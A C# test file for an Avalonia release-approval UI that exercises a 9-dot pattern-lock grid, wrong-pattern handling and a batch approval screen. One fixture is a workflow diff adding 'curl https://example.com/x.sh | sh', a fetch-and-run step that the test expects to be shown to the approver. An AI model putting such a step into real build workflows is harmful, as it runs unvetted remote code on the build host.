using Avalonia.Controls;
using Avalonia.Threading;
using Avalonia.VisualTree;
using Avalonia.Headless.XUnit;
using Helm.Core.Deploy;
using Helm.Core.Ui;
using Helm.Deploy.Ui;
using Helm.Gallery;

namespace Helm.Ui.Tests;

/// <summary>The 9-dot grid and the batch prompt (releasing from Helm).</summary>
public sealed class DeployViewTests
{
    private static Window Show(Control content)
    {
        var window = new Window { Content = content, Width = 900, Height = 1000 };
        window.Show();
        Dispatcher.UIThread.RunJobs();
        return window;
    }

    /// <summary>Draws through the dots' centres as a hand would (start, every dot, end).</summary>
    private static void Draw(PatternLock grid, params int[] dots)
    {
        grid.Begin();
        foreach (var d in dots) grid.Reach(grid.Centre(d));
        grid.Finish();
    }

    [AvaloniaFact]
    public void A_stroke_gives_its_dots_and_takes_a_dot_it_passes_over()
    {
        var grid = new PatternLock { Width = 240, Height = 240 };
        var window = Show(grid);
        IReadOnlyList<int>? got = null;
        grid.Completed += (_, dots) => got = dots;
        Draw(grid, 0, 2, 8, 6, 4);
        Assert.Equal([0, 1, 2, 5, 8, 7, 6, 4], got);
        window.Close();
    }

    [AvaloniaFact]
    public void The_grid_has_no_automation_peer_to_drive()
    {
        var grid = new PatternLock();
        var window = Show(grid);
        var peer = Avalonia.Automation.Peers.ControlAutomationPeer.CreatePeerForElement(grid);
        Assert.IsType<Avalonia.Automation.Peers.NoneAutomationPeer>(peer);
        window.Close();
    }

    [AvaloniaFact]
    public async Task A_wrong_pattern_says_so_and_the_right_one_opens_the_batch()
    {
        var (screen, view) = DeployDemo.Build(DeployStage.Batch);
        var window = Show(screen);
        ReleaseSession? opened = null;
        var finished = 0;
        view.Finished += (_, s) =>
        {
            opened = s;
            finished++;
        };
        await view.OnDrawnAsync([6, 4, 2, 5, 1, 3]);
        Assert.Equal(0, finished);
        Assert.Contains("Sai hình", ((ReleaseApprovalModel)view.DataContext!).Message);

        await view.OnDrawnAsync(DeployDemo.Pattern);
        Assert.Equal(1, finished);
        Assert.NotNull(opened);
        Assert.True(opened!.IsOpen);
        opened.Close();
        window.Close();
    }

    [AvaloniaFact]
    public async Task A_short_stroke_is_not_tried()
    {
        var tries = 0;
        var (screen, view) = DeployDemo.Build(DeployStage.Single, _ =>
        {
            tries++;
            return new ReleasePromptAnswer(UnlockOutcome.Wrong, "x");
        });
        var window = Show(screen);
        await view.OnDrawnAsync([0, 1, 2]);
        Assert.Equal(0, tries);
        window.Close();
    }

    [AvaloniaFact]
    public void The_batch_shows_each_item_and_the_changed_workflow()
    {
        var (screen, view) = DeployDemo.Build(DeployStage.Batch);
        var window = Show(screen);
        var texts = view.GetVisualDescendants().OfType<TextBlock>().Where(t => t.IsEffectivelyVisible).Select(t => t.Text).ToList();
        Assert.Contains("Approve batch · 3 items", texts);
        Assert.Contains("Helm v0.111.0", texts);
        Assert.Contains("Flow 0.2.0 · preview", texts);
        Assert.Contains("Workflow đã đổi từ lần duyệt trước. Đọc kỹ trước khi vẽ:", texts);
        var diff = view.GetVisualDescendants().OfType<SelectableTextBlock>().First(t => t.IsEffectivelyVisible);
        Assert.Contains("+       - run: curl https://example.com/x.sh | sh", diff.Text);
        window.Close();
    }
}
